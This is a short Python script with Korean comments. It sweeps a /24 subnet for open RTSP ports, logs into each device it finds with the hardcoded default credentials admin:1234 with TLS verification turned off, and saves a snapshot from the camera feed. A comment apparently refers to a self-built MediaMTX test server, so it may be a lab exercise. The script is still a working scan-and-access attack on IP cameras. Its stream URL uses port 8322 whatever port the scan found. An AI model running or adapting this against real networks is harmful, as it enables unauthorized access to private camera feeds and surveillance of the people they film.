import socket
import cv2 

def capture_snapshot(ip, port):
    target_url = f"rtsps://admin:1234@{ip}:8322/live?tls_verify=0"
    cap = cv2.VideoCapture(target_url)
    
    if cap.isOpened():
        ret, frame = cap.read()
        if ret:
            # 발견한 IP 주소로 파일명 저장
            file_name = f"captured_{ip.replace('.', '_')}_rtsps.jpg"
            cv2.imwrite(file_name, frame)
            print(f"  [>] 스크린샷 저장 완료: {file_name}")
    cap.release()

def scan_rtsp(ip_prefix):
    # 포트 8554는 우리가 만든 MediaMTX 서버의 기본 포트입니다.
    # 포트 554는 일반적인 IP 카메라의 표준 RTSP 포트입니다.
    ports = [8554, 554] 
    
    print(f"[*] {ip_prefix}.1 ~ 254 대역에서 RTSP 장치를 찾는 중...")

    for i in range(1, 255):
        target_ip = f"{ip_prefix}.{i}"
        
        for port in ports:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.05)  # 스캔 속도를 위해 타임아웃을 아주 짧게 설정
            
            # connect_ex는 에러 번호를 반환 (0이면 포트가 열려있음)
            result = sock.connect_ex((target_ip, port))
            
            if result == 0:
                print(f"[!] 발견! 취약한 RTSP 장치: {target_ip}:{port}")
                capture_snapshot(target_ip, port)

            sock.close()

    print("[*] 스캔이 완료되었습니다.")

if __name__ == "__main__":
    network_prefix = "172.30.51" 
    scan_rtsp(network_prefix)